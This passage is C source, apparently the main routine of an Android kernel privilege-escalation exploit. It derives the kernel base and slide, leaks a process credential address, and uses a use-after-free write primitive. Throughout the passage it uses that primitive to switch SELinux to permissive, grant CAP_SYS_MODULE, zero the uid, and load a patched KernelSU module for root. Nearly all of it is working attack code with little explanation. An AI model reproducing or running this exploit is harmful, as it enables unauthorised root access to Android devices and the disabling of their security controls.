        return wait_child_main(argc > 2 ? argv[2] : "verify");

    if (argc > 1 && !strcmp(argv[1], "shell"))
        shell_mode = 1;
    if (argc > 1 && !strcmp(argv[1], "leak"))
        leak_only = 1;
    if (argc > 1 && !strcmp(argv[1], "ids"))
        ids_only = 1;
    /* "base": calibration only — create timers, derive slide + linear map,
     * print, exit.  No leak, no plant, no kernel write.  Safe to run more
     * than once per boot because it never arms a timer for the UAF. */
    if (argc > 1 && !strcmp(argv[1], "base"))
        base_only = 1;
    if (argc > 1 && !strcmp(argv[1], "fake"))
    {
        g_fake_stage = 1;
        g_diag = 1;
    }

    raw = malloc(48u << 20);
    if (!raw)
        return 1;
    if (argc > 2 && !strcmp(argv[1], "cpu"))
        g_cpu = atoi(argv[2]);

    if (argv[0] && argv[0][0] == '\0')
        _exit(42);

    {
        struct rlimit rl;

        if (!getrlimit(RLIMIT_NOFILE, &rl))
        {
            rl.rlim_cur = rl.rlim_max;
            if (rl.rlim_cur > 65536)
                rl.rlim_cur = 65536;
            (void)setrlimit(RLIMIT_NOFILE, &rl);
        }
    }

    pin(g_cpu);
    logf("[+] pid=%d cpu=%d\n", getpid(), g_cpu);
    {
        char ctx[64] = "?", enf[8] = "?";

        rd_txt("/proc/self/attr/current", ctx, sizeof(ctx));
        rd_txt("/sys/fs/selinux/enforce", enf, sizeof(enf));
        logf("[env] ctx=%s enforce=%s\n", ctx, enf);
    }
    enable_events();
    kick_rss();
    usleep(50000);

    if (discover_page_types(raw) != 0)
        return 1;
    if (ids_only)
        return 0;

    /* trace 前置清理：确保缓冲够大、事件已开、旧数据清空 */
    wr(TR "/buffer_size_kb", "16384");
    wr(TR "/tracing_on", "0");
    wr(TR "/trace", "\n");
    enable_events();
    usleep(100000);
    {
        char bs[64] = { 0 };
        char ev[64] = { 0 };
        int fd = open(TR "/buffer_size_kb", O_RDONLY | O_CLOEXEC);
        if (fd >= 0) { ssize_t r = read(fd, bs, sizeof(bs) - 1); (void)r; close(fd); }
        fd = open(TR "/events/kmem/kmem_cache_alloc/enable", O_RDONLY | O_CLOEXEC);
        if (fd >= 0) { ssize_t r = read(fd, ev, sizeof(ev) - 1); (void)r; close(fd); }
        logf("[trace] buffer_size_kb=%s kmem_cache_alloc=%s", bs, ev);
    }

    g_base = calibrate_base(raw);
    for (int rtry = 1; !g_base && rtry <= 3; rtry++)
    {
        logf("[base] retry %d/3\n", rtry);
        wr(TR "/tracing_on", "0");
        wr(TR "/trace", "\n");
        enable_events();
        usleep(200000);
        g_base = calibrate_base(raw);
    }
    if (!g_base)
    {
        logf("[-] base calibration failed\n");
        return 1;
    }
    /* Calibration-only stop.  We know slide and the linear-map base;
     * report them and leave.  No timer is armed for the UAF and nothing
     * in the kernel is modified. */
    if (base_only)
    {
        logf("[base] KERNEL_BASE=%#llx\n", g_base);
        logf("[base] SLIDE=%#llx (2MiB aligned: %d)\n", g_slide,
             (int)((g_slide & 0x1fffffULL) == 0));
        logf("[base] STATIC_TIMER_SITE=%#llx\n", (unsigned long long)STATIC_TIMER_SITE);
        logf("[base] runtime_timer_site=%#llx\n",
             (unsigned long long)(STATIC_TIMER_SITE + g_slide));
        logf("[base] selinux_state=%#llx\n",
             (unsigned long long)(SELINUX_STATE_STATIC + g_slide));
        logf("[base] init_cred=%#llx\n",
             (unsigned long long)(INIT_CRED_STATIC + g_slide));
        logf("BASE_ONLY_OK\n");
        return 0;
    }
    prefill_timers(PREFILL_TIMERS);

    pid_t C = -1;
    int go_fd = -1, st_fd = -1;
    unsigned long long R = leak_cred(raw, &C, &go_fd, &st_fd, shell_mode,
                                     &g_child_task);
    if (!R)
    {
        logf("[-] cred leak failed\n");
        return 1;
    }
    logf("[+] child=%d cred=%#llx target=%#llx\n", C, R, R + 8);
    if (leak_only)
    {
        close(go_fd);
        close(st_fd);
        kill(C, SIGKILL);
        waitpid(C, NULL, 0);
        logf("[+] leak-only run complete\n");
        return 0;
    }
    if (g_fake_stage)
        write_ksu_script();
    ensure_pool();
    ensure_raw();

    if (!g_fake_stage)
    {
        struct plant_res r;
        memset(&r, 0, sizeof(r));
        for (int a = 0; a < 3 && !r.ok; a++)
        {
            logf("[+] plant attempt %d/3\n", a + 1);
            run_plant(R + CRED_UID_OFF, 1, 0, &r, raw);
        }
        if (!r.ok)
            park_forever("no successful plant");
    }
    else
    {
        unsigned long long selinux = SELINUX_STATE_STATIC + g_slide - 7;
        int cap_ok = 0, sel_ok = 0, uid_ok = 0;
        int root_ok = 0;

        logf("[diag] real cred=%#llx task=%#llx slide=%#llx selinux=%#llx\n",
             (unsigned long long)R, (unsigned long long)g_child_task,
             (unsigned long long)g_slide, (unsigned long long)selinux);

        /*
         * Asteroids 的 stage 3+4（6.1.172-android14-11 上验证过）：
         *   1) selinux_state.enforcing 清零 → Permissive
         *   2) cred->cap_effective = A（A 的 bit16 就是 CAP_SYS_MODULE）
         *   3) cred->uid/gid 清零
         * 每步写完全从 /proc 验证；之后孩子同进程 finit_module（不 exec）。
         */
        g_write_attempts = 1;

        {
            int a;

            if (read_enforce() == 0)
            {
                sel_ok = 1;
                logf("[diag] selinux already permissive\n");
            }
            for (a = 0; a < 6 && !sel_ok; a++)
            {
                logf("[diag] selinux plant %d/6\n", a + 1);
                if (stage_write(selinux, 0, "diag_selinux", raw, NULL))
                    continue;
                sel_ok = (read_enforce() == 0);
                logf("[diag] selinux verify %d/6 enforce=%d\n", a + 1,
                     read_enforce());
            }
            if (!sel_ok)
                park_forever("selinux write failed; reboot");
        }

        {
            int a;

            for (a = 0; a < 6 && !cap_ok; a++)
            {
                unsigned long long ce;
                int m = (a & 1) ? 4 : 3;

                logf("[diag] CapEff plant %d/6 ptr%s\n", a + 1,
                     m == 3 ? "A" : "B");
                if (stage_write(R + CRED_CAP_EFF_OFF, m, "diag_cap", raw, NULL))
                {
                    churn_prepare(512);
                    churn_release();
                    continue;
                }
                ce = read_pid_status_hex(C, "CapEff");
                logf("[diag] CapEff verify %d/6 CapEff=%#llx bit16=%d\n",
                     a + 1, ce, (int)((ce & 0x10000ULL) != 0));
                cap_ok = (ce & 0x10000ULL) != 0;
            }
            if (!cap_ok)
                park_forever("cap write failed; reboot");
        }

        {
            int a;

            for (a = 0; a < 4 && !uid_ok; a++)
            {
                int u;

                logf("[diag] uid plant %d/4\n", a + 1);
                if (stage_write(R + CRED_UID_OFF, 0, "diag_uid", raw, NULL))
                    continue;
                u = read_pid_uid(C);
                uid_ok = (u == 0);
                logf("[diag] uid verify %d/4 Uid=%d\n", a + 1, u);
            }
        }

        /* 用 ko_patch 把 v3.3.1 官方 ko 的符号改成本次开机的绝对地址 */
        {
            const char *home = getenv("CVE98260_HOME");
            char kin[256], kout[256], ksy[256], kslide[32];
            char *av[6];

            if (!home || !*home)
                home = "/data/local/tmp/cve98260-app";
            snprintf(kin, sizeof(kin), "%s/ksu.ko", home);
            snprintf(kout, sizeof(kout), "%s/ksu_patched.ko", home);
            snprintf(ksy, sizeof(ksy), "%s/syms_min.txt", home);
            snprintf(kslide, sizeof(kslide), "%#llx", g_slide);
            av[0] = (char *)"ko_patch";
            av[1] = kin; av[2] = kout; av[3] = ksy; av[4] = kslide;
            av[5] = (char *)"6.12.69-android16-6-g43b5ab7e247d-abogki561813157-4k";
            logf("[diag] ko_patch slide=%s\n", kslide);
            if (ko_patch_cli(6, av) != 0)
                logf("[-] ko_patch failed\n");
            else
                logf("[diag] ko_patched ready\n");
        }

        logf("[diag] writes cap=%d selinux=%d uid=%d dirty=%d\n",
             cap_ok, sel_ok, uid_ok, g_dirty);
        /*
         * 结果文件由父进程（shell uid 2000）先建好并 chmod 0666：孩子虽然
         * uid 0，但 cap 里不一定有 DAC_OVERRIDE，写 2000 拥有的文件会失败。
         */
        {
            int fd = open("/data/local/tmp/ksu_result",
                          O_WRONLY | O_CREAT | O_TRUNC, 0666);
            if (fd >= 0)
                close(fd);
            (void)chmod("/data/local/tmp/ksu_result", 0666);
        }
        log_summary(C, cap_ok, sel_ok, uid_ok);

        logf("[+] cred writes landed, waking child\n");

        if (write(go_fd, "A", 1) != 1)
            logf("[diag] wake child failed errno=%d\n", errno);
        close(go_fd);
        {
            struct child_report rep;
            struct pollfd pf = { .fd = st_fd, .events = POLLIN };
            ssize_t rn = -1;

            if (poll(&pf, 1, 10000) > 0)
                rn = read(st_fd, &rep, sizeof(rep));
            close(st_fd);
            if (rn == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC)
            {
                logf("[diag] child uid=%d euid=%d fsuid=%d cap_eff=%#x/%#x cap_prm=%#x/%#x ksu=%d/%d cap_ok=%d\n",
                     rep.uid, rep.euid, rep.rsuid, rep.cap_eff_lo, rep.cap_eff_hi,
                     rep.cap_prm_lo, rep.cap_prm_hi,
                     rep.ksu_ret, rep.ksu_errno,
                     (int)((rep.cap_prm_lo & 0x10000u) != 0));
                /* exec 之前 effective 一定是 0，看 permitted 才对 */
                root_ok = (rep.uid == 0 && rep.euid == 0 &&
                           (rep.cap_prm_lo & 0x10000u) != 0);
            }
            else
            {
                logf("[diag] no child report rn=%zd\n", rn);
            }
        }
        if (root_ok)
        {
            int st = 0;

            logf("[diag] ROOT_CRED_OK; waiting for ksud late-load\n");
            if (waitpid(C, &st, 0) >= 0)
                logf("[diag] ksu worker exit=%#x\n", st);
            {
                char res[256] = "?";
                char mod[256] = "(none)";
                FILE *f = fopen("/data/local/tmp/ksu_result", "r");

                if (f)
                {
                    if (!fgets(res, sizeof(res), f))
                        strcpy(res, "?");
                    fclose(f);
                    for (char *p = res; *p; p++)
                        if (*p == '\n' || *p == '\r')
                            *p = ' ';
                }
                f = fopen("/proc/modules", "r");
                if (f)
                {
                    char line[256];

                    while (fgets(line, sizeof(line), f))
                    {
                        if (strstr(line, "ksu") || strstr(line, "KernelSU"))
                        {
                            snprintf(mod, sizeof(mod), "%s", line);
                            for (char *p = mod; *p; p++)
                                if (*p == '\n' || *p == '\r')
                                    *p = ' ';
                            break;
                        }
                    }
                    fclose(f);
                }
                logf("[diag] KSU_RESULT %s\n", res);
                logf("[diag] KSU_MODULE %s\n", mod);
            }
            /* 留一点时间给 App 的日志转发读完最后几行。 */
            usleep(1500000);
            if (g_dirty)
                park_forever("root active but held zombies");
            return 0;
        }
        logf("[-] cred write had no effect\n");
        log_summary(C, cap_ok, sel_ok, uid_ok);
        if (g_dirty)
            park_forever("held zombies after failed write");
        kill(C, SIGKILL);
        waitpid(C, NULL, 0);
        return 1;
    }
    logf("[+] cred writes landed, waking child\n");

    if (write(go_fd, "A", 1) != 1)
        logf("[!] child wake write failed\n");
    close(go_fd);

    {
        struct child_report rep;
        struct pollfd pf = {.fd = st_fd, .events = POLLIN};
        ssize_t rn = -1;

        if (poll(&pf, 1, 10000) > 0)
            rn = read(st_fd, &rep, sizeof(rep));
        close(st_fd);
        if (rn == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC)
        {
            logf("[+] child report uid=%d euid=%d setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
                 rep.uid, rep.euid, rep.setuid_ret, rep.setuid_errno,
                 rep.ruid, rep.reuid, rep.rsuid);
            if (rep.setuid_ret != 0 || rep.reuid != 0)
                logf("[!] child did not reach euid 0\n");
        }
        else
        {
            logf("[!] child report missing (n=%zd)\n", rn);
        }
    }

    {
        int st = 0;

        if (waitpid(C, &st, 0) == C)
            logf("[+] child exit status=%#x\n", st);
    }
    if (g_fake_stage)
        park_forever("fake cred page held; reboot to clean");
    if (g_held)
        park_forever("root shell finished; failed-plant zombies are held");
    logf("[+] done\n");
    return 0;
}
